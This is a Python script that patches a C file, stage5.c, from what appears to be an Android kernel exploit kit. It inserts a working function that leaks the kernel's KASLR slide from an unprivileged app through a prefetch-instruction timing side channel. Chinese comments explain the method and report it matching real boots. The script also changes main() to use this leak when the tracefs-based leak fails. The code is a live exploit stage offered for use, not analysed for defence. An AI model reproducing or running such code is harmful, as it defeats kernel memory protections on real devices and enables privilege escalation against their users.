# -*- coding: utf-8 -*-
import io
p = r'D:\AI Project\NOH-AN01-Kit\probe\stage5.c'
s = io.open(p, encoding='utf-8').read()

# 1) insert prefetch slide leak function after leak_slide definition (before CFG page stuff)
anchor = "#define CFG_PAGE_OFF        0x10"
assert anchor in s
pref = r'''/* ===== 阶段 1（备用）：prefetch 侧信道泄漏 KASLR slide（app 域无 tracefs 权限时用） =====
 * 原理：EL0 的 PRFM 不触发异常，但对已映射/未映射内核 VA 的页表遍历耗时不同。
 * 全 128GB KIMAGE 窗口 2MB 步长扫描：内核镜像（image_size=0x34d8000）对应的连续块耗时显著低
 * （实测 4 tests：真实镜像区间 = 最长低耗时连续段 run=20，其余固定映射区 <=16）。
 * 镜像起始 = 首个低块 B0 - 0x180000（因为 image_start 在 2MB 块内固定偏移 0x80000）。
 * slide = image_start - 0xffffff8008080000。
 * 实测 3 个不同 boot 与 tracefs 基准完全一致。 */
static inline uint64_t pf_tick(void) { uint64_t v; __asm__ volatile("mrs %0, cntvct_el0" : "=r"(v)); return v; }
static inline void pf_prfm(uint64_t a) { __asm__ volatile("prfm pldl1keep, [%0]" :: "r"(a)); }
static int pf_probe(uint64_t a, int reps) {
  uint64_t t0 = pf_tick();
  for (int i = 0; i < reps; i++) pf_prfm(a);
  return (int)(pf_tick() - t0);
}
static int leak_slide_prefetch(uint64_t *out_slide) {
  const int REPS = 4096, PASSES = 2;
  const uint64_t lo = 0xffffff8000000000ULL, hi = 0xffffffa000000000ULL, step = 0x200000ULL;
  const size_t n = (size_t)((hi - lo) / step);
  int *best = malloc(n * sizeof(int));
  if (!best) return 0;
  for (size_t i = 0; i < n; i++) best[i] = 1 << 30;
  pin_to_core(0);
  for (int pass = 0; pass < PASSES; pass++) {
    for (size_t i = 0; i < n; i++) {
      int t = pf_probe(lo + (uint64_t)i * step, REPS);
      if (t < best[i]) best[i] = t;
      if ((i & 1023) == 0) sched_yield();
    }
  }
  /* median */
  int hist[1024]; memset(hist, 0, sizeof(hist));
  size_t cnt = 0;
  for (size_t i = 0; i < n; i++) { int v = best[i]; if (v < 0) v = 0; if (v > 1023) v = 1023; hist[v]++; }
  int med = 0;
  for (int v = 0; v < 1024; v++) { cnt += (size_t)hist[v]; if (cnt >= n / 2) { med = v; break; } }
  int thr = med / 2;
  int bestlen = 0, cur = 0; size_t beststart = 0, start = 0;
  for (size_t i = 0; i < n; i++) {
    if (best[i] <= thr) {
      if (!cur) start = i;
      cur++;
      if (cur > bestlen) { bestlen = cur; beststart = start; }
    } else cur = 0;
  }
  free(best);
  uint64_t B0 = lo + (uint64_t)beststart * step;
  uint64_t slide = B0 - 0x180000ULL - 0xffffff8008080000ULL;
  LOG("[*] prefetch scan: median=%d thr=%d run=%d B0=%016llx candidate=%016llx",
      med, thr, bestlen, (unsigned long long)B0, (unsigned long long)slide);
  if (bestlen < 8) return 0;
  if (slide >= (128ULL << 30)) return 0;
  if (slide & 0x1fffffULL) return 0;
  *out_slide = slide;
  return 1;
}

'''
s = s.replace(anchor, pref + anchor, 1)

# 2) main: log path from argv, slide fallback
old_main_head = '''int main(int argc, char **argv) {
  (void)argc; (void)argv;
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);

  g_t0_ms = now_ms();
  g_logfd = open("/data/local/tmp/stage34.log", O_WRONLY | O_CREAT | O_TRUNC | O_APPEND | O_CLOEXEC, 0644);
  LOG("==== stage5 start ==== uid=%d pid=%d", getuid(), getpid());'''
new_main_head = '''int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  const char *logpath = "/data/local/tmp/stage34.log";
  if (argc > 1 && argv[1] && argv[1][0]) logpath = argv[1];

  g_t0_ms = now_ms();
  g_logfd = open(logpath, O_WRONLY | O_CREAT | O_TRUNC | O_APPEND | O_CLOEXEC, 0644);
  LOG("==== stage5 start ==== uid=%d pid=%d log=%s", getuid(), getpid(), logpath);'''
assert old_main_head in s
s = s.replace(old_main_head, new_main_head, 1)

old_slide = '''  if (!leak_slide(&g_slide)) { LOG("[-] KASLR slide leak failed"); return 2; }
  g_text = SLIDE_LINK_BASE + g_slide;'''
new_slide = '''  if (!leak_slide(&g_slide)) {
    LOG("[-] tracefs slide leak failed (errno=%d), trying prefetch side-channel...", errno);
    if (!leak_slide_prefetch(&g_slide)) { LOG("[-] KASLR slide leak failed (both tracefs and prefetch)"); return 2; }
    LOG("[+] KASLR slide leaked via prefetch side-channel");
  }
  g_text = SLIDE_LINK_BASE + g_slide;'''
assert old_slide in s
s = s.replace(old_slide, new_slide, 1)

io.open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('stage5.c patched: prefetch slide fallback + argv log path')
